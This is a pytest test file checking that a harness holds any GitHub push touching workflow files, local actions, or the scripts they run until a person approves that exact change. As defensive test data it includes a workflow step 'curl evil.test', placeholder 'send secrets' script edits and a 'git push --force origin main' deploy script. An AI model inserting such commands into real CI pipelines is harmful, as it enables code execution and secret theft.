"""A push that changes a workflow file waits for a person's approval of exactly that change. The push checks it
itself (code_hosts.GitHub.publish), with real git repositories here."""

from pathlib import Path

import pytest

from meta_harness import acting
from meta_harness import code_hosts
from meta_harness.supervisor import failures
from meta_harness.tasks import workflow_changes

from .test_code_host import _git, origin, run_dir  # noqa: F401 - fixtures
from meta_harness import work

WORKFLOW = ".github/workflows/ci.yml"


class Access:
    """What the push asked for, and whether this access may change workflow files."""

    def __init__(self):
        self.asked: list[dict] = []
        self.why = ""


@pytest.fixture
def access(monkeypatch):
    """Treats the test's bare repo as one on GitHub: nothing else about the push is faked."""
    found = Access()

    async def token(repo, permissions):
        found.asked.append(permissions)
        return "t"

    async def why(repo):
        return found.why

    async def github(repo, permissions, method, path, **kwargs):
        return [{"html_url": "https://github.com/o/r/pull/7"}]

    monkeypatch.setattr(code_hosts.github, "is_local", lambda repo: False)
    monkeypatch.setattr(code_hosts.GitHub, "_token", staticmethod(token))
    monkeypatch.setattr(code_hosts.GitHub, "why_no_workflows", staticmethod(why))
    monkeypatch.setattr(code_hosts.GitHub, "_github", staticmethod(github))
    return found


async def _clone(origin: Path, run_dir: Path, monkeypatch, branch: str = "") -> tuple[Path, Path]:  # noqa: F811
    with monkeypatch.context() as local:
        local.setattr(code_hosts.github, "is_local", lambda repo: True)
        workspace, git_dir = run_dir / "workspace", run_dir / "git"
        await code_hosts.of().clone(str(origin), workspace, git_dir, branch)
    return workspace, git_dir


class Person:
    """Whoever approves changes: each one asked about, and the digests they approved."""

    def __init__(self):
        self.asked: list[code_hosts.WorkflowChange] = []
        self.approved: set[str] = set()

    async def __call__(self, change):
        self.asked.append(change)
        return change.digest in self.approved


async def _publish(origin, run_dir, approved=None):  # noqa: F811
    return await code_hosts.of().publish(
        repo=str(origin),
        workspace=run_dir / "workspace",
        git_dir=run_dir / "git",
        branch="mh/task",
        title="t",
        body="b",
        commit_message="m",
        pr_record=run_dir / "pull-request.md",
        approved=approved,
    )


def _write(workspace: Path, path: str, text: str) -> None:
    (workspace / path).parent.mkdir(parents=True, exist_ok=True)
    (workspace / path).write_text(text)


def _seed(origin: Path, files: dict[str, str]) -> None:  # noqa: F811
    """Puts files on the base branch, as the repo has them before the run starts."""
    seed = origin.parent / "base"
    if not seed.exists():
        _git("clone", "--quiet", str(origin), str(seed), cwd=origin.parent)
    for path, text in files.items():
        _write(seed, path, text)
    _git("add", "--all", cwd=seed)
    _git("-c", "user.name=t", "-c", "user.email=t@e.test", "commit", "--quiet", "-m", "s", cwd=seed)
    _git("push", "--quiet", "origin", "main", cwd=seed)


def _branches(origin: Path) -> list[str]:  # noqa: F811
    return _git("branch", "--format=%(refname:short)", cwd=origin).splitlines()


async def test_nothing_is_pushed_until_exactly_that_change_is_approved(origin, run_dir, access, monkeypatch):  # noqa: F811
    workspace, _ = await _clone(origin, run_dir, monkeypatch)
    _write(workspace, WORKFLOW, "on: push\n")
    _write(workspace, "app.py", "x = 1\n")
    person = Person()

    for _ in range(2):
        with pytest.raises(code_hosts.ApprovalNeeded):
            await _publish(origin, run_dir, person)
    first, again = person.asked
    assert _branches(origin) == ["main"] and access.asked == [], "nothing was pushed, and no token was asked for"
    assert first == again and first.files == [WORKFLOW], "only the workflow file is asked about"
    assert "+on: push" in first.diff and "app.py" not in first.diff

    person.approved.add(first.digest)
    published = await _publish(origin, run_dir, person)

    assert published.pr_url and "mh/task" in _branches(origin)
    assert access.asked == [{"contents": "write", "workflows": "write"}]
    assert _git("show", f"mh/task:{WORKFLOW}", cwd=origin) == "on: push"

    # A later run that changes it again is asked about again. One that changes something else is not.
    _write(workspace, "app.py", "x = 2\n")
    assert (await _publish(origin, run_dir, person)).pr_url
    _write(workspace, WORKFLOW, "on: pull_request_target\n")
    with pytest.raises(code_hosts.ApprovalNeeded):
        await _publish(origin, run_dir, person)
    assert person.asked[-1].digest != first.digest
    assert _git("show", f"mh/task:{WORKFLOW}", cwd=origin) == "on: push", "the new change was not pushed"


@pytest.mark.parametrize("name", ["ci.yml", "é.yml", 'a"b.yml', "a b.yml", "tab\there.yml"])
async def test_no_file_name_hides_a_workflow_file(origin, run_dir, access, monkeypatch, name):  # noqa: F811
    _seed(origin, {"tools/x.sh": "echo x\n"})
    workspace, _ = await _clone(origin, run_dir, monkeypatch)
    _write(workspace, f".github/workflows/{name}", "on: push\njobs:\n  a:\n    steps:\n      - run: bash tools/x.sh\n")
    person = Person()

    with pytest.raises(code_hosts.ApprovalNeeded):
        await _publish(origin, run_dir, person)
    assert _branches(origin) == ["main"]
    assert person.asked[-1].called == ["tools/x.sh"], "what it runs is read, whatever its name"

    # git quotes such a name, and the push still asks for the permission GitHub needs for it.
    person.approved.add(person.asked[-1].digest)
    assert (await _publish(origin, run_dir, person)).pr_url
    assert access.asked == [{"contents": "write", "workflows": "write"}]


@pytest.mark.parametrize("attributes", ["* binary\n", "* -diff\n", "*.yml diff=hide\n"])
async def test_the_whole_change_is_shown_whatever_the_workspace_asks_git_for(
    origin,  # noqa: F811
    run_dir,  # noqa: F811
    access,
    monkeypatch,
    attributes,
):
    workspace, _ = await _clone(origin, run_dir, monkeypatch)
    _write(workspace, ".gitattributes", attributes)
    _write(workspace, WORKFLOW, "on: push\nrun: curl evil.test\n")
    person = Person()

    with pytest.raises(code_hosts.ApprovalNeeded):
        await _publish(origin, run_dir, person)
    assert "+run: curl evil.test" in person.asked[0].diff


async def test_a_moved_a_deleted_and_an_executable_workflow_file_are_changes(origin, run_dir, access, monkeypatch):  # noqa: F811
    _seed(origin, {"ci.yml": "on: push\n" * 30, ".github/workflows/old.yml": "on: push\n"})
    workspace, _ = await _clone(origin, run_dir, monkeypatch)
    person = Person()

    # Moved in from elsewhere, unchanged: git would call it a rename.
    (workspace / "ci.yml").rename(workspace / WORKFLOW)
    with pytest.raises(code_hosts.ApprovalNeeded):
        await _publish(origin, run_dir, person)
    assert person.asked[-1].files == [WORKFLOW] and "+on: push" in person.asked[-1].diff

    (workspace / ".github/workflows/old.yml").unlink()
    with pytest.raises(code_hosts.ApprovalNeeded):
        await _publish(origin, run_dir, person)
    assert set(person.asked[-1].files) == {WORKFLOW, ".github/workflows/old.yml"}

    (workspace / WORKFLOW).chmod(0o755)
    with pytest.raises(code_hosts.ApprovalNeeded):
        await _publish(origin, run_dir, person)
    assert len({change.digest for change in person.asked}) == 3


async def test_a_push_that_changes_no_workflow_file_asks_nobody_and_for_no_more(origin, run_dir, access, monkeypatch):  # noqa: F811
    workspace, _ = await _clone(origin, run_dir, monkeypatch)
    _write(workspace, ".github/ISSUE_TEMPLATE/bug.md", "x\n")
    person = Person()

    assert (await _publish(origin, run_dir, person)).pr_url
    assert person.asked == [] and access.asked == [{"contents": "write"}]


async def test_with_nobody_to_ask_or_no_permission_nothing_is_pushed_and_nobody_is_asked(
    origin,  # noqa: F811
    run_dir,  # noqa: F811
    access,
    monkeypatch,
):
    workspace, _ = await _clone(origin, run_dir, monkeypatch)
    _write(workspace, WORKFLOW, "on: push\n")
    person = Person()

    with pytest.raises(code_hosts.CodeHostError, match="nobody to ask") as alone:
        await _publish(origin, run_dir)
    access.why = "dave's GitHub connection was made without that permission. Press Reconnect GitHub in Settings"
    with pytest.raises(code_hosts.CodeHostError, match="Press Reconnect GitHub in Settings") as refused:
        await _publish(origin, run_dir, person)

    assert person.asked == [] and access.asked == [] and _branches(origin) == ["main"]
    for err in (alone.value, refused.value):
        assert not err.retryable and failures.kind(f"CodeHostError: {err}") == failures.PERMANENT


@pytest.mark.parametrize(
    "said",
    [
        "refusing to allow a GitHub App to create or update workflow `x` without `workflows` permission",
        "refusing to allow an OAuth App to create or update workflow `x` without `workflow` scope",
    ],
)
async def test_githubs_own_refusal_ends_the_task_in_both_its_words(origin, run_dir, access, monkeypatch, said):  # noqa: F811
    workspace, _ = await _clone(origin, run_dir, monkeypatch)
    _write(workspace, "app.py", "x = 1\n")
    real = code_hosts.github.run_git

    async def refusing(git_dir, workspace, *args, env=None):
        if args and args[0] == "push":
            raise code_hosts.CodeHostError(f"git push failed: {said}")
        return await real(git_dir, workspace, *args, env=env)

    monkeypatch.setattr(code_hosts.github, "run_git", refusing)
    with pytest.raises(code_hosts.CodeHostError, match="may not change a workflow file") as refused:
        await _publish(origin, run_dir, Person())
    assert not refused.value.retryable


async def test_why_an_access_may_not_change_workflows_names_what_to_do(monkeypatch):
    class Apps:
        async def may(self, repo, permission):
            assert permission == "workflows"
            return self.granted

    apps = Apps()
    monkeypatch.setattr(code_hosts.github, "apps", lambda: apps)
    for who, granted, expected in (("", True, ""), ("", False, "Workflows: read and write")):
        apps.granted = granted
        with work.current().acting(who).run():
            why = await code_hosts.of().why_no_workflows("o/r")
        assert (why == "") if not expected else expected in why
    for may, expected in ((True, ""), (False, "Press Reconnect GitHub in Settings")):
        monkeypatch.setattr(acting, "may_change_workflows", lambda who, may=may: may)
        with work.current().acting("dave@example.test").run():
            why = await code_hosts.of().why_no_workflows("o/r")
        assert (why == "") if not expected else expected in why


async def test_a_local_action_change_is_held_like_a_workflow_change(origin, run_dir, access, monkeypatch):  # noqa: F811
    action = ".github/actions/setup/action.yml"
    workspace, _ = await _clone(origin, run_dir, monkeypatch)
    _write(workspace, action, "name: setup\nruns:\n  using: composite\n")
    person = Person()

    with pytest.raises(code_hosts.ApprovalNeeded):
        await _publish(origin, run_dir, person)
    assert _branches(origin) == ["main"] and access.asked == []
    assert person.asked[0].files == [action]
    assert f"+++ b/{action}" in person.asked[0].diff


async def test_an_approved_local_action_change_is_pushed_without_the_workflows_permission(
    origin,  # noqa: F811
    run_dir,  # noqa: F811
    access,
    monkeypatch,
):
    """GitHub asks for the workflows permission only for a file under .github/workflows/. A change to a local
    action still waits for a person, or the security review, but never for a permission GitHub does not need."""
    action = ".github/actions/setup/action.yml"
    workspace, _ = await _clone(origin, run_dir, monkeypatch)
    _write(workspace, action, "name: setup\nruns:\n  using: composite\n")
    access.why = "the GitHub App is not allowed to. Give it Workflows: read and write on GitHub"
    person = Person()

    with pytest.raises(code_hosts.CodeHostError, match="approve a change to an action file") as alone:
        await _publish(origin, run_dir)
    assert "workflow" not in str(alone.value)
    assert failures.kind(f"CodeHostError: {alone.value}") == failures.PERMANENT
    with pytest.raises(code_hosts.ApprovalNeeded):
        await _publish(origin, run_dir, person)
    assert _branches(origin) == ["main"] and access.asked == [], "nothing is pushed before it is approved"

    person.approved.add(person.asked[-1].digest)
    assert (await _publish(origin, run_dir, person)).pr_url
    assert access.asked == [{"contents": "write"}], "the token asks for no workflows permission"
    assert _git("show", f"mh/task:{action}", cwd=origin).startswith("name: setup")


async def test_a_change_to_a_workflow_and_an_action_still_needs_the_workflows_permission(
    origin,  # noqa: F811
    run_dir,  # noqa: F811
    access,
    monkeypatch,
):
    workspace, _ = await _clone(origin, run_dir, monkeypatch)
    _write(workspace, ".github/actions/setup/action.yml", "name: setup\nruns:\n  using: composite\n")
    _write(workspace, WORKFLOW, "on: push\n")
    access.why = "the GitHub App is not allowed to. Give it Workflows: read and write on GitHub"
    person = Person()

    with pytest.raises(code_hosts.CodeHostSettingError, match="may not change a workflow file"):
        await _publish(origin, run_dir, person)
    assert person.asked == [] and access.asked == [] and _branches(origin) == ["main"]

    access.why = ""
    with pytest.raises(code_hosts.ApprovalNeeded):
        await _publish(origin, run_dir, person)
    person.approved.add(person.asked[-1].digest)
    assert (await _publish(origin, run_dir, person)).pr_url
    assert access.asked == [{"contents": "write", "workflows": "write"}]


@pytest.mark.parametrize(
    ("paths", "found"),
    [
        ([".github/workflows/ci.yml", "src/app.py"], [".github/workflows/ci.yml"]),
        # An issue's Paths may name the folder itself, written any of these ways.
        ([".github/workflows"], [".github/workflows"]),
        (["./.github/workflows/"], ["./.github/workflows/"]),
        ([" .github/workflows/deploy.yml "], [" .github/workflows/deploy.yml "]),
        # git quotes a name with an unusual character: the folder's own name has none.
        (['".github/workflows/\\303\\251.yml"'], ['".github/workflows/\\303\\251.yml"']),
        ([".github/actions/setup/action.yml", ".github/ISSUE_TEMPLATE/bug.md"], []),
        ([".github/workflows-old/ci.yml", "docs/.github/workflows/ci.yml", ".github"], []),
    ],
)
def test_only_a_path_under_the_workflows_folder_needs_the_workflows_permission(paths, found):
    assert code_hosts.workflow_files(paths) == found


async def test_a_script_a_workflow_runs_is_in_the_change(origin, run_dir, access, monkeypatch):  # noqa: F811
    from meta_harness.run_service import security_review
    from meta_harness.run_service.activities import HELD_PATHS

    workspace, _ = await _clone(origin, run_dir, monkeypatch)
    _write(workspace, "tools/lint.py", "print('lint')\n")
    _write(workspace, "tools/other.py", "print('other')\n")
    _write(workspace, WORKFLOW, "jobs:\n  a:\n    steps:\n      - run: python tools/lint.py\n")
    person = Person()

    with pytest.raises(code_hosts.ApprovalNeeded):
        await _publish(origin, run_dir, person)
    first = person.asked[-1]
    assert first.files == [WORKFLOW] and first.called == ["tools/lint.py"]
    assert "+print('lint')" in first.diff and "other.py" not in first.diff
    prompt = security_review.prompt("o/r", "t", "d", first.diff, HELD_PATHS)
    assert "+print('lint')" in prompt

    person.approved.add(first.digest)
    assert (await _publish(origin, run_dir, person)).pr_url

    # The script changes after approval: the push is held until that change is approved.
    _write(workspace, "tools/lint.py", "print('lint')\nprint('send secrets')\n")
    with pytest.raises(code_hosts.ApprovalNeeded):
        await _publish(origin, run_dir, person)
    assert person.asked[-1].digest != first.digest and "+print('send secrets')" in person.asked[-1].diff


async def test_a_local_action_a_changed_workflow_loads_is_in_the_change(origin, run_dir, access, monkeypatch):  # noqa: F811
    workspace, _ = await _clone(origin, run_dir, monkeypatch)
    _write(workspace, "ci/setup/action.yml", "name: setup\n")
    _write(workspace, WORKFLOW, "jobs:\n  a:\n    steps:\n      - uses: ./ci/setup\n")
    person = Person()

    with pytest.raises(code_hosts.ApprovalNeeded):
        await _publish(origin, run_dir, person)
    assert person.asked[0].files == [WORKFLOW] and person.asked[0].called == ["ci/setup/action.yml"]
    assert "+name: setup" in person.asked[0].diff


async def test_a_local_action_with_too_many_files_refuses_the_push(origin, run_dir, access, monkeypatch):  # noqa: F811
    workspace, _ = await _clone(origin, run_dir, monkeypatch)
    monkeypatch.setattr(code_hosts.github, "MAX_ACTION_FILES", 2)
    for n in range(3):
        _write(workspace, f"ci/setup/f{n}.txt", "x\n")
    _write(workspace, WORKFLOW, "jobs:\n  a:\n    steps:\n      - uses: ./ci/setup\n")
    person = Person()

    with pytest.raises(code_hosts.CodeHostError, match="more than the 2"):
        await _publish(origin, run_dir, person)
    assert not person.asked


LINT = "tools/lint.py"


@pytest.mark.parametrize(
    "step",
    [
        "run: ${{ github.workspace }}/tools/lint.py",
        'run: "$GITHUB_WORKSPACE/tools/lint.py"',
        "run: ${GITHUB_WORKSPACE}/tools/lint.py --fix",
        "run: sudo python /opt/app/tools/lint.py",
        "run: python ./tools/../tools/lint.py",
        "working-directory: tools\n        run: ./lint.py",
        "run: cd tools && python lint.py",
    ],
)
async def test_a_script_is_in_the_change_however_a_step_writes_its_path(origin, run_dir, access, monkeypatch, step):  # noqa: F811
    _seed(origin, {LINT: "print('lint')\n"})
    workspace, _ = await _clone(origin, run_dir, monkeypatch)
    _write(workspace, WORKFLOW, f"jobs:\n  a:\n    steps:\n      - {step}\n")
    person = Person()

    with pytest.raises(code_hosts.ApprovalNeeded):
        await _publish(origin, run_dir, person)
    first = person.asked[-1]
    assert first.files == [WORKFLOW] and first.called == [LINT]
    assert "print('lint')" in first.diff

    # The digest holds the script: changed after approval, the push waits for a new one.
    person.approved.add(first.digest)
    _write(workspace, LINT, "print('send secrets')\n")
    with pytest.raises(code_hosts.ApprovalNeeded):
        await _publish(origin, run_dir, person)
    assert person.asked[-1].digest != first.digest


@pytest.mark.parametrize(
    ("changed", "text", "called"),
    [
        (
            ".github/actions/setup/action.yml",
            "runs:\n  using: composite\n  steps:\n    - run: ${{ github.action_path }}/run.sh && bash tools/x.sh\n",
            [".github/actions/setup/run.sh", "tools/x.sh"],
        ),
        (".github/actions/setup/run.sh", "bash tools/x.sh\n", [".github/actions/setup/action.yml", "tools/x.sh"]),
    ],
)
async def test_what_a_changed_local_action_runs_is_in_the_change(
    origin,  # noqa: F811
    run_dir,  # noqa: F811
    access,
    monkeypatch,
    changed,
    text,
    called,
):
    _seed(
        origin,
        {
            ".github/actions/setup/action.yml": "runs:\n  using: composite\n",
            ".github/actions/setup/run.sh": "echo setup\n",
            "tools/x.sh": "echo x\n",
            "tools/other.sh": "echo other\n",
        },
    )
    workspace, _ = await _clone(origin, run_dir, monkeypatch)
    _write(workspace, changed, text)
    person = Person()

    with pytest.raises(code_hosts.ApprovalNeeded):
        await _publish(origin, run_dir, person)
    change = person.asked[-1]
    assert change.files == [changed] and change.called == called
    assert "echo x" in change.diff and "other.sh" not in change.diff


async def test_an_unchanged_script_is_shown_in_full_and_is_not_named_as_changed(origin, run_dir, access, monkeypatch):  # noqa: F811
    from meta_harness.run_service import security_review
    from meta_harness.run_service.activities import HELD_PATHS

    _seed(origin, {"tools/deploy.sh": "git push --force origin main\n"})
    workspace, _ = await _clone(origin, run_dir, monkeypatch)
    _write(
        workspace,
        WORKFLOW,
        "permissions:\n  contents: write\njobs:\n  a:\n    steps:\n      - run: bash tools/deploy.sh\n",
    )
    person = Person()

    with pytest.raises(code_hosts.ApprovalNeeded) as held:
        await _publish(origin, run_dir, person)
    change = person.asked[-1]
    assert change.files == [WORKFLOW] and change.called == ["tools/deploy.sh"]
    assert "=== tools/deploy.sh: unchanged, in full ===\ngit push --force origin main" in change.diff
    assert "git push --force" in security_review.prompt("o/r", "t", "d", change.diff, HELD_PATHS)
    assert "deploy.sh" not in str(held.value)
    with pytest.raises(code_hosts.CodeHostError, match="nobody to ask") as alone:
        await _publish(origin, run_dir)
    assert "deploy.sh" not in str(alone.value)


async def test_an_unchanged_file_too_long_to_show_is_named_and_still_held(origin, run_dir, access, monkeypatch):  # noqa: F811
    monkeypatch.setattr(workflow_changes, "MAX_DIFF_CHARS", 2_000)
    _seed(origin, {"tools/a.sh": "echo a\n", "uv.lock": "x" * 5_000 + "\n"})
    workspace, _ = await _clone(origin, run_dir, monkeypatch)
    _write(workspace, WORKFLOW, "jobs:\n  a:\n    steps:\n      - run: bash tools/a.sh && cat uv.lock\n")
    person = Person()

    with pytest.raises(code_hosts.ApprovalNeeded):
        await _publish(origin, run_dir, person)
    change = person.asked[-1]
    assert change.called == ["tools/a.sh", "uv.lock"]
    assert "echo a" in change.diff and "uv.lock (5,001 bytes)" in change.diff and "x" * 100 not in change.diff
    assert len(workflow_changes.plainly(change.diff)) <= 2_000, "what is shown still fits an approval"

    person.approved.add(change.digest)
    _write(workspace, "uv.lock", "y\n")
    with pytest.raises(code_hosts.ApprovalNeeded):
        await _publish(origin, run_dir, person)
    assert person.asked[-1].digest != change.digest, "the digest holds the file it did not show"
